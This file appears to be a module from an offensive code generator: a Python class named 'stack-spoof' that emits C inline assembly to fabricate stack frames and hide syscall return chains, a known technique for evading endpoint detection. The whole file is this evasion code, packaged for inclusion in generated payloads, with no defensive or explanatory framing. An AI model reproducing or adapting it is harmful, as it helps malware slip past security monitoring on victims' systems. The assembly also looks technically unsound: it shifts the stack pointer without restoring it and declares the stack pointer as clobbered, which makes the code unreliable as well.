class _stack_spoof:
    def __init__(self):
        self.name = "stack-spoof"
        self.desc = "Stack Spoof fabricates RBP frame to hide syscall RIP chains"

    def gen_header(self):
        return "void _spoof_stack(void* return_addr);"

    def gen_helpers(self):
        return """
static void* _get_stack_ptr(void) {
    void* rsp = 0;
    __asm__ (
        "movq %%rsp, %0\\n\\t"
        : "=r" (rsp)
    );
    return rsp;
}

static void _set_rbp(void* rbp_val) {
    __asm__ (
        "movq %0, %%rbp\\n\\t"
        :
        : "r" (rbp_val)
    );
}

static void _push_value(void* val) {
    __asm__ (
        "pushq %0\\n\\t"
        :
        : "r" (val)
    );
}

static void _sub_rsp(unsigned long bytes) {
    __asm__ (
        "subq %0, %%rsp\\n\\t"
        :
        : "r" (bytes)
    );
}
"""

    def gen_code(self):
        return """
void _spoof_stack(void* return_addr) {
    #if defined(_WIN64)
    void* fake_rbp = 0;

    __asm__ (
        "subq $32, %%rsp\\n\\t"
        "movq %%rsp, %0\\n\\t"
        "movq %1, (%%rsp)\\n\\t"
        "movq %%rsp, %%rbp\\n\\t"
        : "=r" (fake_rbp)
        : "r" (return_addr)
        : "rsp", "rbp"
    );
    #else
    __asm__ (
        "subl $16, %%esp\\n\\t"
        "movl %%esp, %%ebp\\n\\t"
        "movl %0, (%%esp)\\n\\t"
        :
        : "r" (return_addr)
        : "esp", "ebp"
    );
    #endif
}

void _spoof_stack_nested(void* frame_ptr, void* return_addr) {
    #if defined(_WIN64)
    __asm__ (
        "pushq %1\\n\\t"
        "movq %%rsp, %%rbp\\n\\t"
        "movq %0, -8(%%rbp)\\n\\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "rbp", "rsp"
    );
    #else
    __asm__ (
        "pushl %1\\n\\t"
        "movl %%esp, %%ebp\\n\\t"
        "movl %0, -4(%%ebp)\\n\\t"
        :
        : "r" (frame_ptr), "r" (return_addr)
        : "ebp", "esp"
    );
    #endif
}
"""
